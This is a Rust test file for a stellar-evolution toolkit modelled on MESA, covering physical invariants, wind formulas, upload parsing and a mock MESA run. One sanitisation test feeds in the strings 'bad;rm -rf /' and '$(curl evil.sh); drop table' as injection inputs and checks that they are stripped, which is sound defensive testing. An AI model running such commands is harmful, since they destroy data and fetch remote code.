    use super::*;

    #[test]
    fn solar_track_satisfies_stefan_boltzmann_and_monotonic_age() {
        let req = mesa_preset_request("solar_1msun").expect("solar preset must exist");
        let res = run_mesa_toolkit(&req);
        assert_eq!(res.toolkit_id, "mesa");
        assert_eq!(res.track.len(), 140);
        assert!(res.summary.ms_lifetime_myr > 7000.0 && res.summary.ms_lifetime_myr < 13000.0);
        assert!(res.summary.final_mass_msun >= 0.50 && res.summary.final_mass_msun <= 1.0);
        assert_eq!(res.summary.spectral_type_zams, "G");

        let mut prev_age = -1.0;
        let mut prev_mass = res.config.initial_mass_msun + 1e-9;
        for pt in &res.track {
            assert!(pt.age_yr >= prev_age, "age must be monotonically non-decreasing");
            assert!(pt.mass_msun <= prev_mass + 1e-12, "mass must be monotonically non-increasing");
            prev_age = pt.age_yr;
            prev_mass = pt.mass_msun;

            // Exact Stefan-Boltzmann invariant: log L = 2 log R + 4 (log Teff - log T_sun)
            let recon_log_l = 2.0 * pt.log_r_rsun + 4.0 * (pt.log_teff_k - LOG_T_EFF_SUN);
            assert!(
                (pt.log_l_lsun - recon_log_l).abs() < 1e-9,
                "Stefan-Boltzmann mismatch: {} vs {}",
                pt.log_l_lsun,
                recon_log_l
            );

            // Kippenhahn mass coordinate bounds
            assert!(pt.conv_core_top_msun >= 0.0 && pt.conv_core_top_msun <= pt.mass_msun + 1e-9);
            assert!(pt.overshoot_top_msun >= pt.conv_core_top_msun - 1e-9);
            assert!(pt.overshoot_top_msun <= pt.mass_msun + 1e-9);
            assert!(pt.conv_env_bot_msun <= pt.mass_msun + 1e-9);
            assert!(pt.he_core_mass_msun <= pt.mass_msun + 1e-9);
            assert!(pt.co_core_mass_msun <= pt.he_core_mass_msun + 1e-9);
            assert!(pt.center_h1 + pt.center_he4 + pt.center_c12 <= 1.0 + 1e-6);
        }
    }

    #[test]
    fn massive_stars_burn_faster_and_have_larger_convective_cores() {
        let low = run_mesa_toolkit(&mesa_preset_request("solar_1msun").unwrap());
        let mid = run_mesa_toolkit(&mesa_preset_request("intermediate_5msun").unwrap());
        let high = run_mesa_toolkit(&mesa_preset_request("massive_15msun").unwrap());
        let wr = run_mesa_toolkit(&mesa_preset_request("massive_40msun_wr").unwrap());

        assert!(low.summary.ms_lifetime_myr > mid.summary.ms_lifetime_myr * 20.0);
        assert!(mid.summary.ms_lifetime_myr > high.summary.ms_lifetime_myr * 3.0);
        assert!(high.summary.ms_lifetime_myr > wr.summary.ms_lifetime_myr);

        // 1 Msun has a radiative core on the MS (convective core only appears later during He burning),
        // while massive stars have large convective cores from ZAMS onward.
        assert_eq!(low.track[0].conv_core_top_msun, 0.0);
        assert!(high.track[0].conv_core_top_msun / 15.0 > 0.30);
        assert!(high.summary.max_conv_core_frac > low.summary.max_conv_core_frac);
        assert!(wr.summary.max_conv_core_frac > high.summary.max_conv_core_frac);
        assert!(wr.summary.remnant_type.contains("Black Hole"));
        assert!(high.summary.remnant_type.contains("Neutron Star"));
    }

    #[test]
    fn massive_stars_evolve_smoothly_across_hertzsprung_gap_without_luminosity_crash() {
        for preset in ["massive_15msun", "massive_40msun_wr"] {
            let req = mesa_preset_request(preset).expect("massive preset must exist");
            let res = run_mesa_toolkit(&req);
            let tams = res
                .markers
                .iter()
                .find(|m| m.id == "tams")
                .expect("TAMS marker must exist");
            let subgiant_pts: Vec<&MesaTrackPoint> = res
                .track
                .iter()
                .filter(|pt| pt.phase == MesaPhase::Subgiant)
                .collect();
            assert!(!subgiant_pts.is_empty(), "{preset} must include subgiant/Hertzsprung-gap steps");

            let mut prev_log_l = tams.log_l_lsun;
            for pt in &subgiant_pts {
                let edd_cap = pt.mass_msun.log10() + LOG10_3P2E4 - 0.02;
                let on_edd_cap = (pt.log_l_lsun - edd_cap).abs() < 1e-6;
                assert!(
                    pt.log_l_lsun >= tams.log_l_lsun - if on_edd_cap { 0.05 } else { 1e-6 },
                    "{preset}: unphysical post-TAMS luminosity crash: {} < TAMS {}",
                    pt.log_l_lsun,
                    tams.log_l_lsun
                );
                assert!(
                    on_edd_cap || pt.log_l_lsun >= prev_log_l - 1e-6,
                    "{preset}: non-monotonic Hertzsprung-gap luminosity drop: {} < {}",
                    pt.log_l_lsun,
                    prev_log_l
                );
                prev_log_l = pt.log_l_lsun;
            }
        }
    }

    #[test]
    fn overshooting_extends_main_sequence_lifetime_for_convective_cores() {
        let base = MesaToolkitRequest {
            initial_mass_msun: 5.0,
            overshoot_f_ov: 0.0,
            ..Default::default()
        };
        let high_ov = MesaToolkitRequest {
            initial_mass_msun: 5.0,
            overshoot_f_ov: 0.04,
            ..Default::default()
        };
        let r0 = run_mesa_toolkit(&base);
        let r1 = run_mesa_toolkit(&high_ov);
        assert!(r1.summary.ms_lifetime_myr > r0.summary.ms_lifetime_myr * 1.15);
        assert!(r1.summary.max_conv_core_frac > r0.summary.max_conv_core_frac);
    }

    #[test]
    fn lower_metallicity_produces_hotter_and_brighter_zams() {
        let metal_poor = MesaToolkitRequest {
            initial_mass_msun: 1.0,
            metallicity_z: 0.0003,
            ..Default::default()
        };
        let metal_rich = MesaToolkitRequest {
            initial_mass_msun: 1.0,
            metallicity_z: 0.03,
            ..Default::default()
        };
        let r_poor = run_mesa_toolkit(&metal_poor);
        let r_rich = run_mesa_toolkit(&metal_rich);
        assert!(r_poor.summary.zams_log_l > r_rich.summary.zams_log_l);
        assert!(r_poor.summary.zams_log_teff > r_rich.summary.zams_log_teff);
    }

    #[test]
    fn zero_wind_scheme_strictly_conserves_stellar_mass() {
        let req = MesaToolkitRequest {
            initial_mass_msun: 15.0,
            wind_scheme: MesaWindScheme::None,
            wind_eta: 0.0,
            ..Default::default()
        };
        let res = run_mesa_toolkit(&req);
        assert!((res.summary.final_mass_msun - 15.0).abs() < 1e-12);
        assert!(res.summary.total_mass_lost_msun.abs() < 1e-12);
        for pt in &res.track {
            assert!((pt.mass_msun - 15.0).abs() < 1e-12);
        }
    }

    #[test]
    fn nan_and_inf_inputs_are_clamped_cleanly_without_nan_outputs() {
        let req = MesaToolkitRequest {
            preset: Some("bad;rm -rf /".to_string()),
            initial_mass_msun: f64::NAN,
            metallicity_z: f64::INFINITY,
            overshoot_f_ov: f64::NEG_INFINITY,
            wind_scheme: MesaWindScheme::Dutch,
            wind_eta: f64::NAN,
            mixing_length_alpha: f64::INFINITY,
            n_steps: 999_999,
            project_name: "$(curl evil.sh); drop table".to_string(),
        };
        let res = run_mesa_toolkit(&req);
        assert_eq!(res.track.len(), 240);
        assert!(res.summary.zams_log_l.is_finite());
        assert!(res.summary.ms_lifetime_myr.is_finite());
        assert!(res.summary.final_mass_msun.is_finite());
        for pt in &res.track {
            assert!(pt.age_yr.is_finite());
            assert!(pt.log_l_lsun.is_finite());
            assert!(pt.log_teff_k.is_finite());
            assert!(pt.log_tc_k.is_finite());
            assert!(pt.log_rhoc_cgs.is_finite());
        }
        // Zero script injection in exported inlist and bash launcher
        assert!(!res.inlist_project.contains("$("));
        assert!(!res.inlist_project.contains(';'));
        assert!(!res.run_mesa_sh.contains("$(curl"));
        assert!(!res.run_mesa_sh.contains("; drop"));
        assert!(res.bibtex.contains("Paxton2011ApJS..192....3P"));
        assert!(res.bibtex.contains("Paxton2019ApJS..243...10P"));
    }

    #[test]
    fn bridge_status_never_exposes_raw_host_paths() {
        let status = detect_mesa_bridge();
        assert_eq!(status.toolkit_id, "mesa");
        assert!(status.native_available);
        let json = serde_json::to_string(&status).expect("serialize status");
        assert!(!json.contains("python_executable"));
        if let Some(ref v) = status.mesa_version {
            assert!(!v.contains('/'));
            assert!(!v.contains('\\'));
        }
        if let Some(ref v) = status.py_mesa_reader_version {
            assert!(!v.contains('/'));
            assert!(!v.contains('\\'));
        }
    }

    #[test]
    fn zams_fits_extreme_primordial_zero_and_super_solar_metallicity() {
        let zs = [
            -1.0e-4,
            0.0,
            1.0e-5 * Z_SUN_ASPLUND09,
            1.0e-3 * Z_SUN_ASPLUND09,
            Z_SUN_ASPLUND09,
            10.0 * Z_SUN_ASPLUND09,
        ];
        for z in zs {
            let log_l = zams_log_l_lsun(1.0, z);
            let log_r = zams_log_r_rsun(1.0, z);
            let log_teff = stefan_boltzmann_log_teff(log_l, log_r);
            let log_g = surface_gravity_log_g(1.0, log_r);
            assert!(log_l.is_finite(), "log_l not finite at Z={z}");
            assert!(log_r.is_finite(), "log_r not finite at Z={z}");
            assert!(log_teff.is_finite(), "log_teff not finite at Z={z}");
            assert!(log_g.is_finite(), "log_g not finite at Z={z}");
            let teff_k = 10.0_f64.powf(log_teff);
            assert!(
                (4000.0..=11500.0).contains(&teff_k),
                "1 M_sun ZAMS T_eff unphysical at Z={z}: {teff_k} K"
            );
        }
    }

    #[test]
    fn blocker_wind_rgb_is_continuous_as_eta_approaches_zero() {
        let rgb_state = WindEvalState {
            phase: MesaPhase::Rgb,
            log_l_lsun: 2.5,
            log_r_rsun: 1.5,
            log_teff_k: 3.6,
            mass_msun: 2.0,
            metallicity_z: Z_SUN_ASPLUND09,
        };
        let mdot_zero = compute_wind_mdot_msun_yr(MesaWindScheme::Blocker, 0.0, &rgb_state);
        let mdot_tiny = compute_wind_mdot_msun_yr(MesaWindScheme::Blocker, 1.0e-6, &rgb_state);
        let mdot_02 = compute_wind_mdot_msun_yr(MesaWindScheme::Blocker, 0.2, &rgb_state);
        let mdot_04 = compute_wind_mdot_msun_yr(MesaWindScheme::Blocker, 0.4, &rgb_state);

        assert_eq!(mdot_zero, 0.0);
        assert!(
            mdot_tiny < 1.0e-12,
            "Blocker RGB wind must approach 0 continuously as eta -> 0+, got {mdot_tiny:.3e}"
        );
        // Must scale linearly with eta (no hidden eta.max(0.5) floor)
        let ratio = mdot_04 / mdot_02;
        assert!(
            (ratio - 2.0).abs() < 1.0e-12,
            "Blocker RGB wind at eta=0.4 must be 2x eta=0.2 (matching exported inlist), got ratio={ratio}"
        );
    }

    #[test]
    fn wave96c_batch34_mesa_golden_parity() {
        // Verify fast wind formulas match direct textbook 10^x/powf formulas within <= 1e-12 rel err
        let test_cases = [
            (MesaWindScheme::Reimers, 0.5, MesaPhase::Rgb, 2.8, 1.7, 3.62, 1.0, Z_SUN_ASPLUND09),
            (MesaWindScheme::Reimers, 0.5, MesaPhase::WhiteDwarf, -0.5, -1.8, 4.6, 0.6, Z_SUN_ASPLUND09),
            (MesaWindScheme::Blocker, 0.2, MesaPhase::Agb, 3.6, 2.3, 3.50, 3.2, Z_SUN_ASPLUND09),
            (MesaWindScheme::Blocker, 0.2, MesaPhase::Rgb, 2.4, 1.4, 3.65, 4.8, Z_SUN_ASPLUND09),
            (MesaWindScheme::Dutch, 0.8, MesaPhase::MainSequence, 4.4, 0.72, 4.48, 15.0, Z_SUN_ASPLUND09),
            (MesaWindScheme::Dutch, 1.0, MesaPhase::WolfRayet, 5.5, 0.65, 4.75, 24.0, 0.005),
            (MesaWindScheme::Dutch, 0.8, MesaPhase::Supergiant, 4.8, 2.6, 3.58, 14.0, Z_SUN_ASPLUND09),
        ];
        for (scheme, eta, phase, log_l, log_r, log_teff, m, z) in test_cases {
            let st = WindEvalState {
                mass_msun: m,
                log_l_lsun: log_l,
                log_r_rsun: log_r,
                log_teff_k: log_teff,
                metallicity_z: z,
                phase,
            };
            let got = compute_wind_mdot_msun_yr(scheme, eta, &st);
            let l = 10.0_f64.powf(log_l.clamp(-2.5, 6.8));
            let r = 10.0_f64.powf(log_r.clamp(-2.5, 3.6));
            let teff = 10.0_f64.powf(log_teff.clamp(3.3, 5.3));
            let m_c = m.max(0.45);
            let z_rel = (z / Z_SUN_ASPLUND09).clamp(0.005, 3.0);
            let expected = match scheme {
                MesaWindScheme::None => 0.0,
                MesaWindScheme::Reimers => {
                    let b = 4.0e-13 * eta * l * r / m_c;
                    if phase == MesaPhase::WhiteDwarf { b * 1e-4 } else { b.min(5.0e-4) }
                }
                MesaWindScheme::Blocker => {
                    let reim = 4.0e-13 * l * r / m_c;
                    if phase == MesaPhase::Agb {
                        (4.83e-9 * eta * l.powf(2.7) / m_c.powf(2.1) * reim).min(8.0e-4)
                    } else if phase == MesaPhase::WhiteDwarf {
                        1e-13
                    } else {
                        (eta * reim).min(2.0e-4)
                    }
                }
                MesaWindScheme::Dutch => {
                    if phase == MesaPhase::WhiteDwarf {
                        1e-13
                    } else if teff >= 10_000.0 {
                        let lm = -6.697
                            + 2.194 * (l / 1.0e5).log10()
                            - 1.313 * (m_c / 30.0).log10()
                            + 0.933 * (teff / 40_000.0).log10()
                            + 0.85 * z_rel.log10();
                        let wr = if phase == MesaPhase::WolfRayet { 3.5 } else { 1.0 };
                        (eta * wr * 10.0_f64.powf(lm.clamp(-11.0, -3.5))).min(5.0e-4)
                    } else {
                        let lm = 1.769 * log_l - 1.676 * log_teff - 8.158 + 0.5 * z_rel.log10();
                        (eta * 10.0_f64.powf(lm.clamp(-11.0, -3.5))).min(5.0e-4)
                    }
                }
            };
            let rel_err = (got - expected).abs() / expected.abs().max(1e-30);
            assert!(
                rel_err <= 1.0e-12,
                "MESA wind parity mismatch for {scheme:?}/{phase:?}: got={got:.15e}, expected={expected:.15e}, rel={rel_err:.3e}"
            );
        }

        // Verify fused summary reductions match independent scans across all 5 presets
        for preset in [
            "solar_1msun",
            "intermediate_5msun",
            "massive_15msun",
            "massive_40msun_wr",
            "metal_poor_pop2",
        ] {
            let req = mesa_preset_request(preset).unwrap();
            let res = run_mesa_toolkit(&req);
            let exp_peak_l = res.track.iter().map(|p| p.log_l_lsun).fold(f64::NEG_INFINITY, f64::max);
            let exp_max_r = 10.0_f64.powf(res.track.iter().map(|p| p.log_r_rsun).fold(f64::NEG_INFINITY, f64::max));
            let exp_max_cc = res.track.iter().map(|p| p.conv_core_top_msun / res.config.initial_mass_msun).fold(0.0_f64, f64::max);
            assert!((res.summary.peak_log_l - exp_peak_l).abs() <= 1e-12);
            assert!((res.summary.max_radius_rsun - exp_max_r).abs() / exp_max_r.max(1e-30) <= 1e-12);
            assert!((res.summary.max_conv_core_frac - exp_max_cc).abs() <= 1e-12);
        }
    }

    #[test]
    fn wave109e_batch68_mesa_golden_parity() {
        // Verify shared-ln(p) MS/He power-law hoisting, WindEvalCache, and cached log10(M)
        // preserve exact Stefan-Boltzmann, surface-gravity, and MS/He track parity within <= 1e-12.
        for preset in [
            "solar_1msun",
            "intermediate_5msun",
            "massive_15msun",
            "massive_40msun_wr",
            "metal_poor_pop2",
        ] {
            let req = mesa_preset_request(preset).unwrap();
            let res = run_mesa_toolkit(&req);
            let z = res.config.metallicity_z;
            let m0 = res.config.initial_mass_msun;
            let f_ov = res.config.overshoot_f_ov;
            let eff_f_ov = if m0 >= 1.12 { f_ov } else { 0.0 };
            let zams_log_l = zams_log_l_lsun(m0, z);
            let zams_log_r = zams_log_r_rsun(m0, z);
            let log_m0_tams = m0.log10().clamp(-0.3, 1.8);
            let tams_log_l = zams_log_l + 0.32 + 0.14 * log_m0_tams + 2.5 * eff_f_ov;
            let tams_log_r = zams_log_r + 0.24 + 0.22 * log_m0_tams + 3.0 * eff_f_ov;
            let n_steps = res.config.n_steps;

            for (i, pt) in res.track.iter().enumerate() {
                // Exact surface gravity parity vs direct surface_gravity_log_g
                let exp_log_g = surface_gravity_log_g(pt.mass_msun, pt.log_r_rsun);
                assert!(
                    (pt.log_g_cgs - exp_log_g).abs() <= 1.0e-12,
                    "MESA {preset} step {i} log_g parity mismatch: got={}, exp={}",
                    pt.log_g_cgs,
                    exp_log_g
                );
                // Exact MS power-law parity vs direct powf
                let u = (i as f64) / ((n_steps - 1) as f64);
                if u <= 0.42 {
                    let p = (u / 0.42).clamp(0.0, 1.0);
                    let exp_log_l = lerp(zams_log_l, tams_log_l, p.powf(1.35));
                    let exp_log_r = lerp(zams_log_r, tams_log_r, p.powf(1.65));
                    let exp_x_c = (res.config.initial_x * (1.0 - p.powf(1.15)))
                        .clamp(0.0, res.config.initial_x);
                    assert!(
                        (pt.log_l_lsun - exp_log_l).abs() <= 1.0e-12 * exp_log_l.abs().max(1.0),
                        "MESA {preset} step {i} MS log_l mismatch"
                    );
                    assert!(
                        (pt.log_r_rsun - exp_log_r).abs() <= 1.0e-12 * exp_log_r.abs().max(1.0),
                        "MESA {preset} step {i} MS log_r mismatch"
                    );
                    assert!(
                        (pt.center_h1 - exp_x_c).abs() <= 1.0e-12,
                        "MESA {preset} step {i} MS center_h1 mismatch"
                    );
                }
            }
        }
    }

    #[test]
    fn solar_convective_envelope_base_uses_mass_coordinate_above_0p95() {
        let req = mesa_preset_request("solar_1msun").unwrap();
        let res = run_mesa_toolkit(&req);
        let zams = &res.track[0];
        assert!(
            zams.conv_env_bot_msun > 0.95 && zams.conv_env_bot_msun <= 1.0,
            "1 Msun ZAMS convective envelope base in mass coordinate must be > 0.95 Msun (got {})",
            zams.conv_env_bot_msun
        );
    }

    #[test]
    fn intermediate_5msun_has_monotonic_he_core_and_consistent_he_burn_shell() {
        let req = mesa_preset_request("intermediate_5msun").unwrap();
        let res = run_mesa_toolkit(&req);
        let mut prev_he = 0.0_f64;
        for pt in &res.track {
            if matches!(
                pt.phase,
                MesaPhase::Subgiant | MesaPhase::Rgb | MesaPhase::CoreHeBurn | MesaPhase::Agb
            ) {
                assert!(
                    pt.he_core_mass_msun + 1e-9 >= prev_he,
                    "He core shrank at step {} ({:?}): {} < {}",
                    pt.model_number,
                    pt.phase,
                    pt.he_core_mass_msun,
                    prev_he
                );
                prev_he = pt.he_core_mass_msun;
            }
            if pt.phase == MesaPhase::CoreHeBurn {
                assert!(
                    pt.co_core_mass_msun <= pt.he_burn_top_msun + 1e-9,
                    "CO core ({}) exceeded He burning top ({}) at step {}",
                    pt.co_core_mass_msun,
                    pt.he_burn_top_msun,
                    pt.model_number
                );
                assert!(
                    pt.he_burn_top_msun <= pt.he_core_mass_msun + 1e-9,
                    "He burning top exceeded He core at step {}",
                    pt.model_number
                );
            }
        }
    }

    #[test]
    fn white_dwarf_mass_below_chandrasekhar_even_with_wind_none_and_coarse_steps() {
        for mass in [5.0, 7.5] {
            let req = MesaToolkitRequest {
                preset: None,
                initial_mass_msun: mass,
                wind_scheme: MesaWindScheme::None,
                wind_eta: 0.0,
                n_steps: 48,
                ..Default::default()
            };
            let res = run_mesa_toolkit(&req);
            let last = res.track.last().unwrap();
            assert_eq!(last.phase, MesaPhase::WhiteDwarf);
            assert!(
                last.mass_msun < 1.4,
                "WD final mass for {mass} Msun with wind=None must be < 1.4 Msun, got {}",
                last.mass_msun
            );
            assert!(
                last.log_eps_nuc_max < -5.0,
                "WD nuclear burning must be extinct, got log_eps_nuc_max={}",
                last.log_eps_nuc_max
            );
        }
    }

    #[test]
    fn half_solar_mass_he_wd_skips_core_he_burn_and_agb_with_zero_carbon() {
        let req = MesaToolkitRequest {
            preset: None,
            initial_mass_msun: 0.5,
            ..Default::default()
        };
        let res = run_mesa_toolkit(&req);
        assert_eq!(res.summary.remnant_type, "He White Dwarf");
        for pt in &res.track {
            assert_ne!(pt.phase, MesaPhase::CoreHeBurn);
            assert_ne!(pt.phase, MesaPhase::Agb);
            assert_eq!(pt.center_c12, 0.0);
            assert_eq!(pt.co_core_mass_msun, 0.0);
        }
        let last = res.track.last().unwrap();
        assert_eq!(last.phase, MesaPhase::WhiteDwarf);
        assert!(last.center_he4 > 0.9);
        assert!(last.log_eps_nuc_max < -5.0);
    }

    #[test]
    fn overshoot_does_not_shift_radiative_core_tams_and_public_helpers_guard_nan() {
        let r0 = run_mesa_toolkit(&MesaToolkitRequest {
            preset: None,
            initial_mass_msun: 1.0,
            overshoot_f_ov: 0.0,
            ..Default::default()
        });
        let r1 = run_mesa_toolkit(&MesaToolkitRequest {
            preset: None,
            initial_mass_msun: 1.0,
            overshoot_f_ov: 0.05,
            ..Default::default()
        });
        let tams0 = r0.markers.iter().find(|m| m.id == "tams").unwrap();
        let tams1 = r1.markers.iter().find(|m| m.id == "tams").unwrap();
        assert!((tams0.log_l_lsun - tams1.log_l_lsun).abs() < 1e-12);
        assert!((tams0.log_teff_k - tams1.log_teff_k).abs() < 1e-12);

        // Public helpers must never return NaN
        assert!(zams_log_l_lsun(f64::NAN, f64::NAN).is_finite());
        assert!(zams_log_r_rsun(f64::NAN, f64::INFINITY).is_finite());
        assert!(stefan_boltzmann_log_teff(f64::NAN, f64::NEG_INFINITY).is_finite());
        assert!(surface_gravity_log_g(f64::NAN, f64::NAN).is_finite());
        assert!(zams_conv_core_fraction(f64::NAN, f64::NAN).is_finite());
        assert!(main_sequence_lifetime_yr(f64::NAN, f64::NAN, f64::NAN).is_finite());
    }

    #[test]
    fn current_mass_eddington_limit_and_honest_engine_mode() {
        let req = mesa_preset_request("massive_40msun_wr").unwrap();
        let res = run_mesa_toolkit(&req);
        assert_eq!(res.engine_mode, "analytical_preview");
        assert!(res.engine_label.contains("Analytical Preview"));
        for pt in &res.track {
            let l_edd = pt.mass_msun.log10() + LOG10_3P2E4;
            assert!(
                pt.log_l_lsun <= l_edd + 1e-9,
                "Step {} exceeded current-mass Eddington limit: {} > {}",
                pt.model_number,
                pt.log_l_lsun,
                l_edd
            );
        }
        let status = detect_mesa_bridge();
        assert!(!status.active_mode.contains("Dual-Engine"));
    }

    #[test]
    fn parse_mesa_upload_native_handles_history_data_and_hrd_csv() {
        let sample_history = "\
         1          2          3
version_number   compiler   build
\"r24.08.1\"      \"gfortran\" \"13.2\"

         1          2          3          4          5          6          7
model_number star_age star_mass log_L log_Teff log_center_T center_h1
         1  1.0e5   1.000  -0.14   3.758   7.15   0.70
        50  4.5e9   0.999   0.00   3.761   7.19   0.35
       120  1.1e10  0.985   2.80   3.540   7.95   0.00
";
        let hist = parse_mesa_upload_native("history.data", sample_history).unwrap();
        assert_eq!(hist.kind, "mesa_history");
        assert_eq!(hist.track.len(), 3);
        assert_eq!(hist.track[0].model_number, 1);
        assert_eq!(hist.track[2].model_number, 120);
        assert!(hist.summary.is_some());
        assert!(!hist.markers.is_empty());

        let sample_csv = "\
label,log_Teff,log_L,log_g,age_yr
Sun,3.7613,0.00,4.44,4.6e9
Arcturus,3.632,2.23,1.66,7.1e9
";
        let csv = parse_mesa_upload_native("observed.csv", sample_csv).unwrap();
        assert_eq!(csv.kind, "hrd_targets");
        assert_eq!(csv.targets.len(), 2);
        assert_eq!(csv.targets[0].label, "Sun");
        assert!((csv.targets[1].log_l_lsun - 2.23).abs() < 1e-9);
    }

    #[cfg(unix)]
    #[test]
    fn execute_local_mesa_binary_parses_history_data_and_enforces_timeout() {
        use std::os::unix::fs::PermissionsExt;

        let mock_mesa =
            crate::subprocess_probe::IsolatedTempDir::create("cgs_mesa_mock_dir").unwrap();
        let data_dir = mock_mesa.path().join("data");
        let work_dir = mock_mesa.path().join("star").join("work");
        std::fs::create_dir_all(&data_dir).unwrap();
        std::fs::create_dir_all(&work_dir).unwrap();
        std::fs::write(data_dir.join("version_number"), "r24.08.1\n").unwrap();

        let star_bin = work_dir.join("star");
        std::fs::write(
            &star_bin,
            r#"#!/bin/sh
set -e
test -n "$MESA_DIR"
test -f inlist
test -f inlist_project
mkdir -p LOGS
cat > LOGS/history.data <<'EOF'
         1          2          3
version_number   compiler   build
"r24.08.1"      "gfortran" "13.2"

         1          2          3          4          5          6          7
model_number star_age star_mass log_L log_Teff log_center_T center_h1
         1  1.0e5   1.000  -0.14   3.758   7.15   0.70
        50  4.5e9   0.998   0.02   3.762   7.19   0.35
       120  1.1e10  0.982   2.85   3.535   7.96   0.00
EOF
"#,
        )
        .unwrap();
        std::fs::set_permissions(&star_bin, std::fs::Permissions::from_mode(0o755)).unwrap();

        let mut res = run_mesa_toolkit(&MesaToolkitRequest::default());
        assert_eq!(res.engine_mode, "analytical_preview");
        assert!(!res.upstream_executed);

        execute_local_mesa_binary(mock_mesa.path(), &mut res, Duration::from_secs(5))
            .expect("mock MESA runner should succeed");
        assert_eq!(res.engine_mode, "upstream");
        assert_eq!(res.engine_label, "Upstream MESA (r24.08.1)");
        assert!(res.upstream_executed);
        assert_eq!(res.track.len(), 3);
        assert_eq!(res.track[2].model_number, 120);
        assert!((res.summary.final_mass_msun - 0.982).abs() < 1e-6);
        assert!(
            !res.upstream_note
                .as_deref()
                .unwrap_or("")
                .contains(mock_mesa.path().to_str().unwrap()),
            "upstream_note must never leak MESA_DIR path"
        );

        // Verify timeout enforcement kills hung MESA binary
        std::fs::write(&star_bin, "#!/bin/sh\nsleep 10\n").unwrap();
        std::fs::set_permissions(&star_bin, std::fs::Permissions::from_mode(0o755)).unwrap();
        let mut res_hang = run_mesa_toolkit(&MesaToolkitRequest::default());
        let err = execute_local_mesa_binary(mock_mesa.path(), &mut res_hang, Duration::from_millis(200))
            .expect_err("hung MESA runner must time out");
        assert!(err.contains("timed out"));
        assert!(!res_hang.upstream_executed);
        assert_eq!(res_hang.engine_mode, "analytical_preview");
    }
}
